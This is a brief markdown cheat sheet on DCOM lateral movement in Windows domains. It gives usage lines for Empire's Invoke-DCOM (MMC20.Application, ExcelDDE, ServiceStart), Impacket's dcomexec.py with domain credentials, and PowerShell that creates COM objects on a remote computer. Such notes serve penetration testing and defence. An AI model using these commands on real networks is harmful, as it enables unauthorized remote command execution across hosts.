# Invoke-DCOM

https://github.com/EmpireProject/Empire/blob/master/data/module_source/lateral_movement/Invoke-DCOM.ps1

```
Import-Module Invoke-DCOM.ps1
Invoke-DCOM -ComputerName <computer> -Method MMC20.Application -Command <command>
```

Other methods:

```
ExcelDDE
ServiceStart
```

# dcomexec 

https://github.com/fortra/impacket/blob/master/examples/dcomexec.py

`python3 dcomexec.py -object MMC20 <domain>/<username>:<password>@<target>`

# Bloodhound

https://support.bloodhoundenterprise.io/hc/en-us/articles/17322336477979-ExecuteDCOM


```
$ComputerName = <target computer name>              # Remote computer
$clsid = "{fbae34e8-bf95-4da8-bf98-6c6e580aa348}"   # GUID of the COM object
$Type = [Type]::GetTypeFromCLSID($clsid, $ComputerName)
$ComObject = [Activator]::CreateInstance($Type)
```
If specifying a COM object by its ProgID:

```
$ComputerName = <target computer name>              # Remote computer
$ProgId = "<NAME>"                                  # GUID of the COM object
$Type = [Type]::GetTypeFromProgID($ProgId, $ComputerName)
$ComObject = [Activator]::CreateInstance($Type)
```


